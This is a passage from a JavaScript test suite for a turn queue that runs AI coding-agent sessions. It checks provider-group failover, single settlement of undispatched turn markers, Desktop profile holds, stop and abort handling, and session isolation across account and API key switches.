      assert.equal(markEndedCalls, 2, `mode=${mode} the whole turn settles once, when it finishes`);
      assert.equal(isMarkerOpen(await task.marker()), false, `mode=${mode} ${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), 0, `mode=${mode}`);
      assert.equal(h.queue.projection(id).error ?? null, null, `mode=${mode}`);
    } else {
      await waitFor(() => !h.queue.projection(id).turnInProgress && order.includes('send:2'));
      await settle();
      if (mode === 'all-rejected') {
        assert.match(String(h.queue.projection(id).error ?? ''), /rejected[^"]*before dispatch/i, `mode=${mode}`);
        assert.equal(markEndedCalls, 2, `mode=${mode} the carried marker is closed once, after the last member`);
        assert.equal(isMarkerOpen(await task.marker()), false, `mode=${mode} ${JSON.stringify(await task.marker())}`);
        assert.equal(await task.restartContinuations(), 0, `mode=${mode} a restart does not resume a turn no member received`);
      } else {
        assert.equal(markEndedCalls, 1, `mode=${mode} an unknown delivery never closes the marker`);
        assert.equal(isMarkerOpen(await task.marker()), true, `mode=${mode} ${JSON.stringify(await task.marker())}`);
        assert.equal(await task.restartContinuations(), 1, `mode=${mode} a restart still resumes once`);
      }
    }
    assert.deepEqual(created.filter(item => item.startsWith('2:')), ['2:down', '2:second'], `mode=${mode}`);
    assert.ok(order.includes('not-started:down:rate_limit'), `mode=${mode} ${order.join(' ')}`);
    assert.equal(order.filter(item => item === 'send:2').length, 1, `mode=${mode} ${order.join(' ')}`);
    assert.equal(handles.reduce((sum, handle) => sum + handle.sent.length, 0), mode === 'second-dispatches' ? 1 : 0, `mode=${mode}`);
    await h.queue.dispose();
  }
});

test('provider group: when every member fails to start the original send failure is returned, not a new error', async t => {
  t = lifoCleanup(t);
  const order = [], row = groupRow('group-all-down');
  const h = createHarness({ providerGroupSend: groupSend(groupRouteExecutor([{ providerId: 'down', agentDeviceId: null, memberKey: 'local' }],
    order, row)), readSession: async () => ({ ...row }), assertProviderExecutionSupported: GROUP_REFUSAL });
  t.after(() => h.queue.dispose());
  h.maker.createSession = async () => { throw Object.assign(new Error('rate limited'), { sdkError: 'rate_limit' }); };
  await h.queue.enqueue('group-all-down', { clientId: 'one', text: 'nowhere to run' });
  await waitFor(() => Boolean(h.queue.projection('group-all-down').error));
  assert.equal(h.queue.projection('group-all-down').error, 'LAZY_CREATE_FAILED: rate limited');
  assert.equal(h.queue.projection('group-all-down').pendingQueue[0].clientId, 'one');
  assert.deepEqual(order, ['execute:first', 'not-started:down:rate_limit']);
});

test('provider group: turn-executor settles an undispatched marker only once per send failure and never prematurely between member attempts', async t => {
  for (const grouped of [false, true]) {
    const id = `single-settle-undispatched-${grouped ? 'group' : 'plain'}`;
    let markEndedCalls = 0;
    let failFirstEnd = true;
    const task = await undispatchedMarkerTask(id, {
      markEnded: async (sessionId, at, _admission, assertUndispatched) => {
        markEndedCalls += 1;
        if (failFirstEnd) {
          failFirstEnd = false;
          throw new Error('disk full on first markEnded');
        }
        return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      },
    });
    const order = [];
    const row = { ...groupRow(id) };
    const { maker } = createRealMarkerMaker(t, {
      send: async () => { throw new TurnDispatchRejectedError('provider rejected before dispatch'); },
    });
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      ...(grouped
        ? {
            providerGroupSend: groupSend(groupRouteExecutor([
              { providerId: 'first', agentDeviceId: null, memberKey: 'local' },
              { providerId: 'second', agentDeviceId: null, memberKey: 'local' },
            ], order, row)),
            readSession: async sessionId => ({ ...(await task.deps.readSession(sessionId)), ...row }),
            assertProviderExecutionSupported: GROUP_REFUSAL,
          }
        : {}),
    });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'once-only', text: 'must settle once' });
    await waitFor(() => Boolean(h.queue.projection(id).error) && !h.queue.projection(id).turnInProgress);
    await settle();
    assert.equal(markEndedCalls, 1, `grouped=${grouped}: undispatched marker must be settled once, not twice`);
    assert.equal(isMarkerOpen(await task.marker()), true, `grouped=${grouped}: marker stays open after its single failed end write`);
    await h.queue.dispose();
    assert.equal(markEndedCalls, 2, `grouped=${grouped}: Host shutdown closes the still-open marker once`);
    assert.equal(isMarkerOpen(await task.marker()), false, `grouped=${grouped}: marker is closed after Host shutdown`);
  }

  const fallbackId = 'single-settle-group-fallback';
  let fallbackMarkEnded = 0;
  const fallbackTask = await undispatchedMarkerTask(fallbackId, {
    markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      fallbackMarkEnded += 1;
      return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
    },
  });
  const fallbackOrder = [];
  const fallbackRow = { ...groupRow(fallbackId) };
  const { maker: fallbackMaker, handles: fallbackHandles } = createRealMarkerMaker(t);
  const createFallback = fallbackMaker.createSession.bind(fallbackMaker);
  fallbackMaker.createSession = async opts => {
    if (opts.providerId === 'first') throw Object.assign(new Error('first member rate limited'), { sdkError: 'rate_limit' });
    return createFallback(opts);
  };
  const fh = createHarness({
    ...fallbackTask.deps,
    getMaker: () => fallbackMaker,
    providerGroupSend: groupSend(groupRouteExecutor([
      { providerId: 'first', agentDeviceId: null, memberKey: 'local' },
      { providerId: 'second', agentDeviceId: null, memberKey: 'local' },
    ], fallbackOrder, fallbackRow)),
    readSession: async sessionId => ({ ...(await fallbackTask.deps.readSession(sessionId)), ...fallbackRow }),
    assertProviderExecutionSupported: GROUP_REFUSAL,
  });
  t.after(() => fh.queue.dispose());
  await fh.queue.enqueue(fallbackId, { clientId: 'fallback-1', text: 'try second member' });
  await waitFor(() => fallbackHandles.some(handle => handle.sent.length === 1));
  await settle();
  assert.equal(fallbackMarkEnded, 0, 'first member failure before dispatch must not settle the marker while second member runs');
  assert.equal(isMarkerOpen(await fallbackTask.marker()), true);
  const live = fallbackHandles.find(handle => handle.sent.length === 1);
  live.emit({ type: 'done', data: {} });
  await waitFor(() => !fh.queue.projection(fallbackId).turnInProgress && fallbackMarkEnded === 1);
  await settle();
  assert.equal(fallbackMarkEnded, 1, 'fallback turn settles its marker exactly once on completion');
  assert.equal(isMarkerOpen(await fallbackTask.marker()), false);
});

test('provider group: a route rejection before dispatchTurn clears running state so Desktop hold can release', async t => {
  for (const mode of ['executor-reject', 'before-send-throw']) {
    const id = `group-pre-dispatch-reject-${mode}`;
    const row = { ...groupRow(id) };
    const executor = mode === 'executor-reject'
      ? {
          async execute() {
            throw new Error('[MODEL_SELECTION_UNAVAILABLE] no member available');
          },
        }
      : {
          async execute(_turn, dispatch) {
            row.providerId = 'first';
            const first = await dispatch(
              { providerId: 'first', agentDeviceId: null, memberKey: 'local' },
              () => { throw new Error('route hook rejected before dispatchTurn'); },
            );
            throw first.error ?? new Error('unexpected completion');
          },
        };
    const h = createHarness({
      providerGroupSend: groupSend(executor),
      readSession: async () => ({ ...row }),
      assertProviderExecutionSupported: GROUP_REFUSAL,
    });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: `pre-${mode}`, text: 'must not stick running' });
    await waitFor(() => Boolean(h.queue.projection(id).error) && !h.queue.projection(id).turnInProgress);
    await settle();
    assert.equal(h.queue.hasRunningTurns(), false, `mode=${mode}: turn.running must be cleared when dispatchSelected throws before dispatchTurn`);
    h.queue.holdForDesktop('Desktop is using the profile');
    assert.equal(await h.queue.releaseDesktopHold(), true, `mode=${mode}: Desktop hold must release cleanly after pre-dispatch group rejection`);
    await h.queue.dispose();
  }
});

test('turn-executor without providerGroupSend: send failure, beforeSend/prepare throw, user abort, and replay each settle undispatched marker once, clear running, and release Desktop hold', async t => {
  for (const mode of ['send-failure', 'prepare-throw', 'before-send-throw', 'user-abort']) {
    const id = `plain-turn-executor-${mode}`;
    let markEndedCalls = 0;
    let failFirstEnd = true;
    const task = await undispatchedMarkerTask(id, {
      markEnded: async (sessionId, at, _admission, assertUndispatched) => {
        markEndedCalls += 1;
        if (failFirstEnd) {
          failFirstEnd = false;
          throw new Error(`disk full on first markEnded (${mode})`);
        }
        return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      },
    });
    const beforeSendEntered = Promise.withResolvers();
    const { maker } = createRealMarkerMaker(t, {
      send: async (_handle, _msg, sendOpts) => {
        if (mode === 'send-failure') throw new TurnDispatchRejectedError('plain send rejected before dispatch');
        if (mode === 'user-abort') {
          beforeSendEntered.resolve();
          await new Promise((_resolve, reject) => {
            sendOpts.signal.addEventListener('abort', () => {
              reject(new TurnDispatchRejectedError('user aborted before vendor dispatch'));
            }, { once: true });
          });
        }
      },
    });
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      ...(mode === 'prepare-throw'
        ? {
            assertProviderExecutionSupported: () => { throw new Error('provider preflight refused before dispatch'); },
          }
        : {}),
      ...(mode === 'before-send-throw'
        ? {
            persistMessage: async (sessionId, input) => {
              if (input.role === 'user') throw new Error('before-send persistence failed');
              h.persisted.push({ sessionId, ...input });
            },
          }
        : {}),
    });
    t.after(() => h.queue.dispose());
    const enqueued = h.queue.enqueue(id, { clientId: `plain-${mode}`, text: `plain ${mode}` });
    if (mode === 'user-abort') {
      await enqueued;
      await beforeSendEntered.promise;
      await h.queue.stop(id);
      await waitFor(() => !h.queue.projection(id).turnInProgress);
    } else {
      await enqueued;
      await waitFor(() => Boolean(h.queue.projection(id).error) && !h.queue.projection(id).turnInProgress);
    }
    await settle();
    assert.equal(h.queue.hasRunningTurns(), false, `mode=${mode}: running must reset without providerGroupSend`);
    if (mode === 'prepare-throw') {
      assert.equal(markEndedCalls, 0, 'prepare-throw fails before start marker is written');
      assert.equal(isMarkerOpen(await task.marker()), false);
    } else {
      assert.equal(markEndedCalls, 1, `mode=${mode}: undispatched marker must settle once, not twice`);
      assert.equal(isMarkerOpen(await task.marker()), true, `mode=${mode}: marker stays open after single failed end write`);
    }
    h.queue.holdForDesktop('Desktop is using the profile');
    assert.equal(await h.queue.releaseDesktopHold(), true, `mode=${mode}: Desktop hold must release cleanly`);
    await h.queue.dispose();
    if (mode === 'send-failure' || mode === 'before-send-throw') {
      assert.equal(markEndedCalls, 2, `mode=${mode}: runtime disposal closes the remaining undispatched marker once`);
      assert.equal(isMarkerOpen(await task.marker()), false, `mode=${mode}: marker is closed after runtime disposal`);
    } else if (mode === 'user-abort') {
      assert.equal(markEndedCalls, 1, 'mode=user-abort: completed stop turn is not re-settled by undispatched cleanup');
    }
  }

  const replayId = 'plain-turn-executor-replay';
  let replayMarkEnded = 0;
  let replayFailFirst = true;
  const replayTask = await undispatchedMarkerTask(replayId, {
    markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      replayMarkEnded += 1;
      if (replayFailFirst) {
        replayFailFirst = false;
        throw new Error('disk full on replay markEnded');
      }
      return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
    },
  });
  const { maker: replayMaker } = createRealMarkerMaker(t, {
    send: async () => { throw new TurnDispatchRejectedError('replay rejected before dispatch'); },
  });
  const r = await assembledRecovery(t, {
    getMaker: () => replayMaker,
    markStarted: replayTask.deps.markStarted,
    markEnded: replayTask.deps.markEnded,
  });
  await r.db.createTask(replayId);
  const replayResult = await r.runtimes[0].replay(replayId, 'replay message', { agentKind: 'claude-code', workingDir: r.db.root });
  assert.equal(replayResult.accepted, false, 'replay pre-dispatch rejection returns accepted=false');
  await settle();
  await drainSessionActiveTurnWrites(replayId);
  const replayMarker = r.db.db.prepare(MARKER_COLUMNS).get(replayId);
  assert.equal(replayMarkEnded, 1, 'replay failure settles undispatched marker once, not twice');
  assert.equal(isMarkerOpen(replayMarker), true, 'replay marker stays open after single failed end write');
  assert.equal(r.h.queue.hasRunningTurns(), false, 'replay failure resets running state');
  r.h.queue.holdForDesktop('Desktop is using the profile');
  assert.equal(await r.h.queue.releaseDesktopHold(), true, 'Desktop hold releases after failed replay');
  await r.h.queue.dispose();
});

test('provider group: turn stays running across pre-reservation member failure barrier for hold, revoke, stop, abortSession, beginStop, release, and single marker settlement', async t => {
  for (const mode of ['hold-release', 'revoke-authority', 'user-stop', 'abort-session', 'begin-stop', 'switch-succeeds']) {
    const id = `group-barrier-${mode}`;
    let markEndedCalls = 0;
    let failFirstEnd = mode === 'revoke-authority';
    const task = await undispatchedMarkerTask(id, {
      markEnded: async (sessionId, at, _admission, assertUndispatched) => {
        markEndedCalls += 1;
        if (failFirstEnd) {
          failFirstEnd = false;
          throw new Error(`disk full on first markEnded (${mode})`);
        }
        return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      },
    });
    const row = { ...groupRow(id) };
    let authority = true;
    let failSecondSend = false;
    let member1Threw = false;
    let member2Sent = 0;
    let checkThrewCode = null;
    let secondErrorCode = null;
    const barrierEntered = Promise.withResolvers();
    const releaseBarrier = Promise.withResolvers();
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async (handle, msg) => {
        if (failSecondSend) throw new TurnDispatchRejectedError('seed open undispatched marker');
        member2Sent += 1;
        handle.sent.push(msg);
      },
    });
    const executor = {
      async execute(turn, dispatch) {
        let sent1 = false;
        const first = await dispatch({ providerId: 'first', agentDeviceId: null, memberKey: 'local' }, () => {
          if (sent1) throw new Error('[PRECONDITION_FAILED] duplicate beforeSend');
          turn.assertSessionCurrent();
          sent1 = true;
        });
        assert.equal(first.kind, 'not-started', `mode=${mode}: first member must fail before reservation`);
        assert.equal(sent1, false, `mode=${mode}: first pre-reservation failure must not call beforeSend`);
        barrierEntered.resolve();
        await releaseBarrier.promise;
        if (mode === 'abort-session' || mode === 'begin-stop') {
          try { turn.assertSessionCurrent(); }
          catch (error) { checkThrewCode = error?.code ?? 'NO_CODE'; }
        }
        let sent2 = false;
        const second = await dispatch({ providerId: 'second', agentDeviceId: null, memberKey: 'local' }, () => {
          if (sent2) throw new Error('[PRECONDITION_FAILED] duplicate beforeSend');
          turn.assertSessionCurrent();
          sent2 = true;
        });
        if (second.kind === 'completed') {
          assert.equal(sent2, true, `mode=${mode}: completed requires beforeSend`);
          turn.assertSessionCurrent();
          return second.result;
        }
        secondErrorCode = second.error?.code ?? 'NO_CODE';
        throw second.error;
      },
    };
    let useGroup = mode !== 'revoke-authority';
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      readSession: async sessionId => ({ ...(await task.deps.readSession(sessionId)), ...row }),
      assertProviderExecutionSupported: mode === 'revoke-authority'
        ? (sessionId, providerId, sdkSessionId) => { if (useGroup) GROUP_REFUSAL(sessionId, providerId, sdkSessionId); }
        : GROUP_REFUSAL,
      statDirectory: async () => {
        if (useGroup && !member1Threw) {
          member1Threw = true;
          throw new Error('first member pre-reservation send throw');
        }
        return { isDirectory: () => true };
      },
      providerGroupSend: groupSend(executor, {
        executor: () => (useGroup && authority ? executor : null),
      }),
    });
    t.after(() => h.queue.dispose());

    if (mode === 'revoke-authority') {
      failSecondSend = true;
      await h.queue.enqueue(id, { clientId: 'seed-open-marker', text: 'seed open marker' });
      await waitFor(() => Boolean(h.queue.projection(id).error) && !h.queue.projection(id).turnInProgress);
      await settle();
      assert.equal(markEndedCalls, 1, 'seed turn fails its first markEnded once');
      assert.equal(isMarkerOpen(await task.marker()), true, 'seed turn leaves an unclosed undispatched marker to carry');
      failSecondSend = false;
      useGroup = true;
      await maker.closeSession(id);
    }
    const baseMarkEnded = markEndedCalls;

    await h.queue.enqueue(id, { clientId: `barrier-${mode}`, text: `barrier ${mode}` });
    await Promise.race([
      barrierEntered.promise,
      waitFor(() => Boolean(h.queue.projection(id).error)).then(() => {
        throw new Error(`mode=${mode}: failed before barrier: ${h.queue.projection(id).error}`);
      }),
    ]);
    await settle();

    assert.equal(h.queue.hasRunningTurns(), true, `mode=${mode}: turn must remain running between member 1 failure and member 2 dispatch`);
    assert.equal(h.queue.projection(id).turnInProgress, true, `mode=${mode}: projection must stay busy across member switch barrier`);
    assert.equal(markEndedCalls, baseMarkEnded, `mode=${mode}: undispatched marker must not settle mid-switch`);

    if (mode === 'hold-release') {
      h.queue.holdForDesktop('Desktop is using the profile');
      assert.equal(await h.queue.releaseDesktopHold(), false, 'releaseDesktopHold must refuse to dispose runtime while group send is between members');
      releaseBarrier.resolve();
      await waitFor(() => !h.queue.hasRunningTurns());
      await settle();
      assert.equal(member2Sent, 0, 'held profile must refuse dispatching member 2');
      assert.equal(markEndedCalls, baseMarkEnded, 'hold-release: no extra markEnded when no marker was written');
      assert.equal(await h.queue.releaseDesktopHold(), true, 'releaseDesktopHold succeeds cleanly after group send exits');
    } else if (mode === 'revoke-authority') {
      authority = false;
      releaseBarrier.resolve();
      await waitFor(() => !h.queue.hasRunningTurns() && !h.queue.projection(id).turnInProgress);
      await settle();
      assert.equal(member2Sent, 0, 'revoked authority must refuse dispatching member 2');
      assert.equal(h.queue.hasRunningTurns(), false);
      assert.equal(markEndedCalls, baseMarkEnded + 1, 'revoke-authority: carried undispatched marker settles once on final group exit');
      assert.equal(isMarkerOpen(await task.marker()), false, 'revoke-authority: carried marker is closed once');
      h.queue.holdForDesktop('Desktop is using the profile');
      assert.equal(await h.queue.releaseDesktopHold(), true, 'revoke-authority: Desktop hold releases after exit');
    } else if (mode === 'user-stop' || mode === 'abort-session') {
      if (mode === 'user-stop') await h.queue.stop(id);
      else await h.queue.abortSession(id);
      assert.equal(markEndedCalls, baseMarkEnded + 1, `${mode}: stop/abort settles marker once`);
      releaseBarrier.resolve();
      await waitFor(() => !h.queue.projection(id).turnInProgress);
      await settle();
      if (mode === 'abort-session') {
        assert.equal(checkThrewCode, 'PRECONDITION_FAILED', 'abort-session: executionCore check must fail with PRECONDITION_FAILED before writing next route');
        assert.equal(secondErrorCode, 'PRECONDITION_FAILED', 'abort-session: send refusal must carry PRECONDITION_FAILED so failurePolicy stays instead of penalizing members');
      }
      assert.equal(member2Sent, 0, `${mode}: stopped turn must not dispatch member 2`);
      assert.equal(h.queue.hasRunningTurns(), false, `${mode}: member 2 must not resurrect turn.running`);
      assert.equal(markEndedCalls, baseMarkEnded + 1, `${mode}: releasing barrier must not double-settle after stop/abort`);
      h.queue.holdForDesktop('Desktop is using the profile');
      assert.equal(await h.queue.releaseDesktopHold(), true, `${mode}: Desktop hold releases cleanly`);
    } else if (mode === 'begin-stop') {
      h.queue.beginStop();
      releaseBarrier.resolve();
      await waitFor(() => !h.queue.hasRunningTurns() && !h.queue.projection(id).turnInProgress);
      await settle();
      assert.equal(checkThrewCode, 'PRECONDITION_FAILED', 'begin-stop: executionCore check must fail with PRECONDITION_FAILED during Host shutdown');
      assert.equal(secondErrorCode, 'PRECONDITION_FAILED', 'begin-stop: member 2 send must be refused with PRECONDITION_FAILED during Host shutdown');
      assert.equal(member2Sent, 0, 'begin-stop: Host shutdown must refuse dispatching member 2');
      assert.equal(h.queue.hasRunningTurns(), false);
    } else {
      releaseBarrier.resolve();
      await waitFor(() => member2Sent === 1 && handles.some(handle => handle.sent.length === 1));
      await settle();
      assert.equal(h.queue.hasRunningTurns(), true, 'switch-succeeds: turn remains running while member 2 executes');
      assert.equal(markEndedCalls, baseMarkEnded, 'switch-succeeds: marker stays open until member 2 finishes');
      const live = handles.find(handle => handle.sent.length === 1);
      live.emit({ type: 'done', data: {} });
      await waitFor(() => !h.queue.projection(id).turnInProgress && markEndedCalls === baseMarkEnded + 1);
      await settle();
      assert.equal(h.queue.hasRunningTurns(), false);
      assert.equal(markEndedCalls, baseMarkEnded + 1, 'switch-succeeds: marker closes exactly once on member 2 done');
      assert.equal(isMarkerOpen(await task.marker()), false);
      h.queue.holdForDesktop('Desktop is using the profile');
      assert.equal(await h.queue.releaseDesktopHold(), true, 'switch-succeeds: Desktop hold releases after done');
    }
    await h.queue.dispose();
  }
});

test('provider group: real makerSendTransaction canRebuildClosedSession re-fences beginStop, profileHold, and terminal on second reservation while keeping normal rebuild single-beforeSend and accepted beginStop intact', async t => {
  for (const mode of ['begin-stop', 'profile-hold', 'terminal', 'normal', 'accepted-begin-stop']) {
    const id = `group-closed-rebuild-${mode}`;
    let markEndedCalls = 0;
    const task = await undispatchedMarkerTask(id, {
      markEnded: async (sessionId, at, _admission, assertUndispatched) => {
        markEndedCalls += 1;
        return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      },
    });
    const row = { ...groupRow(id) };
    let beforeSendCalls = 0;
    let createCount = 0;
    let firstPersistAttempt = true;
    let closedRebuildTriggered = false;
    const acceptedInSend = Promise.withResolvers();
    const releaseAcceptedSend = Promise.withResolvers();
    let queueRef = null;
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async (handle, msg) => {
        if (mode === 'accepted-begin-stop') {
          acceptedInSend.resolve();
          await releaseAcceptedSend.promise;
        }
        handle.sent.push(msg);
      },
    });
    const baseCreate = maker.createSession.bind(maker);
    const session1Listeners = [];
    maker.createSession = async (...args) => {
      createCount += 1;
      if (createCount === 2) {
        closedRebuildTriggered = true;
        if (mode === 'begin-stop') queueRef.beginStop();
        if (mode === 'profile-hold') queueRef.holdForDesktop('Desktop is using the profile');
        if (mode === 'terminal') {
          for (const listener of [...session1Listeners]) {
            listener({ type: 'done', source: 'claude-code', data: {}, turnGeneration: 1 });
          }
          await waitFor(() => markEndedCalls === 1);
          await maker.closeSession(id);
        }
      }
      const sess = await baseCreate(...args);
      if (createCount === 1 && mode === 'terminal') {
        const baseOnEvent = sess.onEvent.bind(sess);
        sess.onEvent = listener => {
          session1Listeners.push(listener);
          const off = baseOnEvent(listener);
          return () => {
            const idx = session1Listeners.indexOf(listener);
            if (idx >= 0) session1Listeners.splice(idx, 1);
            off();
          };
        };
      }
      return sess;
    };
    const executor = {
      async execute(turn, dispatch) {
        let sent = false;
        const settled = await dispatch({ providerId: 'xd-member', agentDeviceId: null, memberKey: 'local' }, () => {
          beforeSendCalls += 1;
          if (sent) throw new Error('[PRECONDITION_FAILED] duplicate beforeSend');
          turn.assertSessionCurrent();
          sent = true;
        });
        if (settled.kind === 'completed') {
          assert.equal(sent, true, `mode=${mode}: completed requires beforeSend`);
          turn.assertSessionCurrent();
          return settled.result;
        }
        throw settled.error;
      },
    };
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      readSession: async sessionId => ({ ...(await task.deps.readSession(sessionId)), ...row }),
      assertProviderExecutionSupported: GROUP_REFUSAL,
      providerGroupSend: groupSend(executor),
      persistMessage: async (sessionId, body) => {
        if (mode !== 'accepted-begin-stop' && firstPersistAttempt && body.role === 'user') {
          firstPersistAttempt = false;
          if (mode === 'terminal') {
            const live = maker.getSession(sessionId);
            Object.defineProperty(live, 'hasStartedClosing', { value: () => true, configurable: true });
          } else {
            await maker.closeSession(sessionId);
          }
          throw Object.assign(new Error('Session is closing before persist'), { code: 'SESSION_CLOSING' });
        }
        return {};
      },
    });
    queueRef = h.queue;
    t.after(() => h.queue.dispose());

    await h.queue.enqueue(id, { clientId: `closed-rebuild-${mode}`, text: `closed rebuild ${mode}` });

    if (mode === 'accepted-begin-stop') {
      await acceptedInSend.promise;
      h.queue.beginStop();
      releaseAcceptedSend.resolve();
      await waitFor(() => handles[0]?.sent.length === 1);
      await settle();
      assert.equal(closedRebuildTriggered, false);
      assert.equal(h.queue.projection(id).error ?? null, null, 'accepted-begin-stop: accepted turn must not be reclassified as failed');
      assert.equal(beforeSendCalls, 1);
      assert.equal(handles[0].sent.length, 1);
      assert.equal(h.queue.hasRunningTurns(), true);
    } else if (mode === 'normal') {
      await waitFor(() => handles.length === 2 && handles[1].sent.length === 1);
      await settle();
      assert.equal(closedRebuildTriggered, true, 'normal: must traverse real canRebuildClosedSession');
      assert.equal(h.queue.projection(id).error ?? null, null);
      assert.equal(handles[0].sent.length, 0);
      assert.equal(handles[1].sent.length, 1, 'normal: rebuilt session dispatches once');
      assert.equal(beforeSendCalls, 1, 'normal: beforeSend must still be called only once across rebuild');
      handles[1].emit({ type: 'done', data: {} });
      await waitFor(() => !h.queue.projection(id).turnInProgress && markEndedCalls === 1);
      await settle();
      assert.equal(h.queue.hasRunningTurns(), false);
      assert.equal(isMarkerOpen(await task.marker()), false);
    } else {
      await waitFor(() => closedRebuildTriggered && ((handles[1]?.sent.length ?? 0) > 0 || (!h.queue.hasRunningTurns() && !h.queue.projection(id).turnInProgress)));
      await settle();
      assert.equal(closedRebuildTriggered, true, `mode=${mode}: must traverse real canRebuildClosedSession`);
      assert.equal(handles.length, 2, `mode=${mode}: rebuild created second session`);
      assert.equal(handles[0].sent.length, 0, `mode=${mode}: first closed session sent nothing`);
      assert.equal(handles[1].sent.length, 0, `mode=${mode}: rebuilt session must refuse dispatch on second reservation`);
      assert.equal(beforeSendCalls, 1, `mode=${mode}: beforeSend was not called a second time`);
      assert.equal(h.queue.hasRunningTurns(), false);
      if (mode === 'profile-hold') {
        assert.equal(markEndedCalls, 0, 'profile-hold: Host must not write markEnded while profile is held for Desktop');
        assert.match(String(h.queue.projection(id).error), /Desktop is using the profile/);
        assert.equal(await h.queue.releaseDesktopHold(), true);
      } else {
        assert.equal(isMarkerOpen(await task.marker()), false, `mode=${mode}: undispatched marker must settle closed`);
        assert.equal(markEndedCalls, 1, `mode=${mode}: undispatched marker settles exactly once`);
        if (mode === 'begin-stop') {
          assert.match(String(h.queue.projection(id).error), /The service is stopping/);
        } else if (mode === 'terminal') {
          assert.match(String(h.queue.projection(id).error), /Host turn was stopped/);
        }
      }
    }
    await h.queue.dispose();
  }
});

test('provider group: turn-executor isolates liveGroupAccount sessions across account switches, API key switches, and pool entry or exit without reusing stale runtimes', async t => {
  t = lifoCleanup(t);
  const id = 'group-account-iso';
  const row = { ...groupRow(id), providerId: 'openai' };
  let inGroup = true;
  let nextRoute = { providerId: 'openai', agentDeviceId: null, memberKey: 'local', accountId: 'acct-a' };
  const executor = {
    async execute(turn, dispatch) {
      let sent = false;
      const settled = await dispatch(nextRoute, () => {
        if (sent) throw new Error('[PRECONDITION_FAILED] duplicate beforeSend');
        turn.assertSessionCurrent();
        turn.assertCallerCurrent();
        sent = true;
      });
      if (settled.kind === 'completed') {
        assert.equal(sent, true);
        return settled.result;
      }
      throw settled.error;
    },
  };
  const h = createHarness({
    readSession: async () => ({ ...row }),
    providerGroupSend: groupSend(executor, {
      isGroupSession: () => inGroup,
      readRow: async () => ({ agentKind: 'claude-code', model: 'stored-model', providerId: 'openai', agentDeviceId: null, remoteHostId: null, sdkSessionId: null }),
    }),
  });
  t.after(() => h.queue.dispose());

  let createCount = 0;
  let closeCount = 0;
  const baseCreate = h.maker.createSession.bind(h.maker);
  const baseClose = h.maker.closeSession.bind(h.maker);
  const baseCloseIfCurrent = h.maker.closeSessionIfCurrent.bind(h.maker);
  h.maker.createSession = async (...args) => {
    createCount += 1;
    const sess = await baseCreate(...args);
    sess.providerId = args[0]?.providerId ?? null;
    sess.agentDeviceId = args[0]?.agentDeviceId ?? null;
    return sess;
  };
  h.maker.closeSession = async (...args) => {
    closeCount += 1;
    return baseClose(...args);
  };
  h.maker.closeSessionIfCurrent = async (...args) => {
    const closed = await baseCloseIfCurrent(...args);
    if (closed) closeCount += 1;
    return closed;
  };

  async function runTurn(clientId, text) {
    const prev = h.maker.getSession(id);
    const prevSent = prev?.sent.length ?? 0;
    await h.queue.enqueue(id, { clientId, text });
    await waitFor(() => {
      const cur = h.maker.getSession(id);
      return Boolean(cur) && (cur !== prev ? cur.sent.length >= 1 : cur.sent.length >= prevSent + 1);
    });
    const live = h.maker.getSession(id);
    assert.ok(live, `${clientId}: live session must exist`);
    live.emit({ type: 'done', data: {} });
    await waitFor(() => !h.queue.projection(id).turnInProgress && !h.queue.hasRunningTurns());
    assert.equal(h.queue.projection(id).error ?? null, null, `${clientId}: no error`);
    return live;
  }

  const s1 = await runTurn('t1-acct-a', 'first on acct-a');
  assert.deepEqual([createCount, closeCount], [1, 0], 'initial pool account creates once');

  const s1Again = await runTurn('t2-acct-a-same', 'continue on acct-a');
  assert.equal(s1Again, s1, 'same subscription account reuses live session');
  assert.deepEqual([createCount, closeCount], [1, 0], 'same subscription account does not close');

  nextRoute = { providerId: 'openai', agentDeviceId: null, memberKey: 'local', accountId: 'acct-b' };
  const s2 = await runTurn('t3-acct-b', 'switch to acct-b');
  assert.notEqual(s2, s1, 'switching subscription account on same providerId creates a fresh session');
  assert.deepEqual([createCount, closeCount], [2, 1], 'previous subscription account session was closed');

  nextRoute = { providerId: 'openai', agentDeviceId: null, memberKey: 'local', apiConnectionId: 'api-work' };
  const s3 = await runTurn('t4-api-key', 'switch to api key');
  assert.notEqual(s3, s2, 'switching from subscription account to API key creates a fresh session');
  assert.deepEqual([createCount, closeCount], [3, 2], 'subscription session was closed before API key session');

  const s3Again = await runTurn('t5-api-key-same', 'continue on api key');
  assert.equal(s3Again, s3, 'same API key reuses live session');
  assert.deepEqual([createCount, closeCount], [3, 2], 'same API key does not close');

  inGroup = false;
  const s4 = await runTurn('t6-exit-pool', 'exit mixed pool');
  assert.notEqual(s4, s3, 'exiting mixed pool closes stamped pool session and creates a fresh plain session');
  assert.deepEqual([createCount, closeCount], [4, 3], 'stamped pool session was closed on non-group turn');

  const s4Again = await runTurn('t7-plain-same', 'continue outside pool');
  assert.equal(s4Again, s4, 'plain non-pool session stays open on subsequent plain turns');
  assert.deepEqual([createCount, closeCount], [4, 3], 'plain non-pool session does not close');

  inGroup = true;
  nextRoute = { providerId: 'openai', agentDeviceId: null, memberKey: 'local', accountId: 'acct-a' };
  const s5 = await runTurn('t8-reenter-pool', 're-enter mixed pool');
  assert.notEqual(s5, s4, 'entering mixed pool with an account closes unstamped plain session');
  assert.deepEqual([createCount, closeCount], [5, 4], 'plain session was closed before account-isolated session');
});

function installCodexRebuildGuard(live) {
  live.requiresModelSwitchRebuild = async model => model !== live.model;
  live.setModel = async model => {
    if (model !== live.model) {
      throw Object.assign(
        new Error('Codex model switch requires rebuilding the current session handle'),
        { code: 'CODEX_MODEL_SWITCH_REQUIRES_REBUILD' },
      );
    }
  };
  return live;
}

